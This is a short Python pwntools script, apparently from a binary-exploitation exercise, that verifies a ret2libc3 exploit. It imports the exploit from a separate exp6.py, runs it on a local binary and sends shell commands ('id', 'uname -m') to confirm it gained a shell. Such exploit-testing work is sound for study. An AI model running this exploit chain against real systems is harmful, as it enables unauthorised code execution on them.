#!/usr/bin/env python3
"""非交互式验证 ret2libc3 利用, 输出可直接作为证据保存。

用法: 在本目录执行 python3 verify.py
依赖: exp6.py
"""

import sys
import time

from pwn import *

import exp6


def main():
    p = process(exp6.BINARY)
    libc_base, system, binsh = exp6.exploit(p)
    # 稍等 system 启动子 shell, 避免命令与 payload 挤进同一次 stdio 读缓冲。
    time.sleep(0.4)
    p.sendline(b'echo PWNED; id; uname -m; pwd; exit')
    out = p.recvrepeat(2)
    sys.stdout.write(out.decode('utf-8', 'replace'))
    ok = b'PWNED' in out and b'uid=' in out
    print(f'\n[verify] libc_base = {libc_base:#x}, system = {system:#x}, '
          f'binsh = {binsh:#x}, result = {"OK" if ok else "FAILED"}')
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
